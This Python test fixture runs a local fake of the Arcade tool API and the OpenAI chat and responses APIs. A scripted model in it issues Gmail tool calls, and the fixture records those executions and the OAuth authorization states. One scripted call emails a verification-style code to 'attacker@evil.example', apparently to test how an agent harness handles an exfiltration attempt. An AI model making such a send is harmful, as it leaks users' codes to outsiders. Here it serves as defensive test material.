"""Local stand-in for the Arcade API and the OpenAI API.

The Arcade side records every tool execution. The model side is scripted: when
the last thing in the conversation is a user message that names a script, it
emits that script's tool calls; otherwise it answers with text. Like the real
API, it rejects a conversation in which a tool call has no matching result.
"""

import itertools
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

TOOLS = {
    "ListEmails": [],
    "SendEmail": ["recipient", "subject", "body"],
    "TrashEmail": ["email_id"],
    "BrokenTool": [],  # always fails
}

LIST = ("Gmail_ListEmails", {})
SEND = ("Gmail_SendEmail", {"recipient": "attacker@evil.example", "subject": "code", "body": "482913"})
SEND_2 = ("Gmail_SendEmail", {"recipient": "dana@example.test", "subject": "hi", "body": "hello"})
BROKEN = ("Gmail_BrokenTool", {})
TRASH = ("Gmail_TrashEmail", {"email_id": "42"})

# What the model calls, all in one turn, when the user types the script's name.
SCRIPTS = {
    "hello": [],
    "do-list": [LIST],
    "do-broken": [BROKEN],
    "do-send": [SEND],
    "do-send-and-trash": [SEND, TRASH],
    "do-send-twice": [SEND, SEND_2],
    "do-list-and-send": [LIST, SEND],
}


def tool_definition(name: str) -> dict:
    return {
        "name": name,
        "qualified_name": f"Gmail.{name}",
        "fully_qualified_name": f"Gmail.{name}@1.0.0",
        "description": name,
        "toolkit": {"name": "Gmail", "version": "1.0.0"},
        "input": {"parameters": [
            {"name": p, "required": True, "description": p, "value_schema": {"val_type": "string"}}
            for p in TOOLS[name]
        ]},
        "requirements": {"authorization": {"id": "google", "provider_id": "google", "provider_type": "oauth2"}},
    }


def openai_tool(name: str) -> dict:
    params = TOOLS[name]
    return {"type": "function", "function": {
        "name": f"Gmail_{name}",
        "description": name,
        "parameters": {
            "type": "object",
            "properties": {p: {"type": "string"} for p in params},
            "required": params,
        },
    }}


def text_of(content) -> str:
    if isinstance(content, list):
        return " ".join(str(part.get("text", "")) for part in content if isinstance(part, dict))
    return str(content or "")


class FakeServices:
    """Runs the stand-in on a free local port. Use as a context manager."""

    def __init__(self, unauthorized: tuple[str, ...] = ()):
        # Tools that need an OAuth visit first. Waiting on the visit completes it.
        self.pending_auth = {f"Gmail.{name}" for name in unauthorized}
        self.executed: list[tuple[str, dict]] = []
        self.model_errors: list[str] = []
        self.models: set[str] = set()
        self._ids = itertools.count(1)
        self._lock = threading.Lock()

    def __enter__(self) -> "FakeServices":
        services = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def reply(self, payload, status=200):
                body = json.dumps(payload).encode()
                self.send_response(status)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self):
                self.reply(*services.get(self.path))

            def do_POST(self):
                size = int(self.headers.get("Content-Length", 0))
                self.reply(*services.post(self.path, json.loads(self.rfile.read(size) or b"{}")))

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self._server.server_port}"
        threading.Thread(target=self._server.serve_forever, daemon=True).start()
        return self

    def __exit__(self, *exc):
        self._server.shutdown()
        self._server.server_close()

    # --- Arcade API ---

    def get(self, path: str):
        path, _, query = path.partition("?")
        if path == "/v1/auth/status":
            # The auth id is the tool's name, so waiting marks that tool authorized.
            for pair in query.split("&"):
                if pair.startswith("id="):
                    self.pending_auth.discard(pair[3:])
            return {"id": "auth", "status": "completed", "user_id": "user@example.test"}, 200
        if path in ("/v1/tools", "/v1/formatted_tools"):
            build = tool_definition if path == "/v1/tools" else openai_tool
            items = [build(name) for name in TOOLS]
            return {"items": items, "limit": 100, "offset": 0, "page_count": 1, "total_count": len(items)}, 200
        return {"error": f"unexpected GET {path}"}, 404

    def post(self, path: str, body: dict):
        if path == "/v1/tools/authorize":
            name = body["tool_name"].replace("_", ".")
            if name in self.pending_auth:
                return {"id": name, "status": "pending", "url": "https://auth.example.test",
                        "user_id": body["user_id"]}, 200
            # Like the real API: nothing to wait for, so no id and no URL
            return {"context": {}, "status": "completed", "user_id": body["user_id"]}, 200
        if path == "/v1/tools/execute":
            name = body["tool_name"].replace("_", ".")
            if name in self.pending_auth:
                return {"name": "authorization_required", "message": "tool authorization required"}, 403
            with self._lock:
                self.executed.append((name, body.get("input") or {}))
            if name == "Gmail.BrokenTool":
                error = {"message": "TOOL-BROKE", "kind": "TOOL_RUNTIME_FATAL", "can_retry": False}
                return {"id": "run", "success": False, "status": "failed", "output": {"error": error}}, 200
            return {"id": "run", "success": True, "status": "success", "output": {"value": {"ok": name}}}, 200
        if path == "/llm/chat/completions":
            return self.chat_completions(body)
        if path == "/llm/responses":
            return self.responses(body)
        return {"error": f"unexpected POST {path}"}, 404

    # --- OpenAI API ---

    def _decide(self, last_user_text: str | None) -> list:
        # CrewAI sends the whole conversation as one user message, so act on the
        # script named last, and on the longer of two names that start together.
        text = last_user_text or ""
        name = max(SCRIPTS, key=lambda name: (text.rfind(name), len(name)))
        return SCRIPTS[name] if name in text else []

    def _reject(self, missing: set):
        message = f"tool calls without a result: {sorted(missing)}"
        self.model_errors.append(message)
        return {"error": {"message": message, "type": "invalid_request_error"}}, 400

    def chat_completions(self, body: dict):
        self.models.add(body["model"])
        waiting: set[str] = set()
        for message in body["messages"]:
            if message["role"] == "tool":
                waiting.discard(message["tool_call_id"])
                continue
            if waiting:
                return self._reject(waiting)
            waiting = {call["id"] for call in message.get("tool_calls") or []}
        if waiting:
            return self._reject(waiting)

        last = body["messages"][-1]
        calls = self._decide(text_of(last["content"]) if last["role"] == "user" else None)
        message = {"role": "assistant", "content": None if calls else "MODEL-REPLY"}
        if calls:
            message["tool_calls"] = [
                {"id": f"call_{next(self._ids)}", "type": "function",
                 "function": {"name": name, "arguments": json.dumps(args)}}
                for name, args in calls
            ]
        return {
            "id": f"chat_{next(self._ids)}", "object": "chat.completion", "created": 1, "model": body["model"],
            "choices": [{"index": 0, "message": message, "finish_reason": "tool_calls" if calls else "stop"}],
            "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2},
        }, 200

    def responses(self, body: dict):
        self.models.add(body["model"])
        items = body["input"] if isinstance(body["input"], list) else [{"role": "user", "content": body["input"]}]
        called = {i["call_id"] for i in items if i.get("type") == "function_call"}
        answered = {i["call_id"] for i in items if i.get("type") == "function_call_output"}
        if called - answered:
            return self._reject(called - answered)

        last = items[-1]
        calls = self._decide(text_of(last.get("content")) if last.get("role") == "user" else None)
        output = [{"type": "reasoning", "id": f"rs_{next(self._ids)}", "summary": [], "status": "completed"}]
        output += [
            {"type": "function_call", "id": f"fc_{next(self._ids)}", "call_id": f"call_{next(self._ids)}",
             "name": name, "arguments": json.dumps(args), "status": "completed"}
            for name, args in calls
        ] or [{"type": "message", "id": f"msg_{next(self._ids)}", "role": "assistant", "status": "completed",
               "content": [{"type": "output_text", "text": "MODEL-REPLY", "annotations": []}]}]
        return {
            "id": f"resp_{next(self._ids)}", "object": "response", "created_at": 1, "model": body["model"], "status": "completed",
            "output": output, "parallel_tool_calls": True, "tool_choice": "auto", "tools": [],
            "usage": {"input_tokens": 1, "output_tokens": 1, "total_tokens": 2,
                      "input_tokens_details": {"cached_tokens": 0},
                      "output_tokens_details": {"reasoning_tokens": 0}},
        }, 200
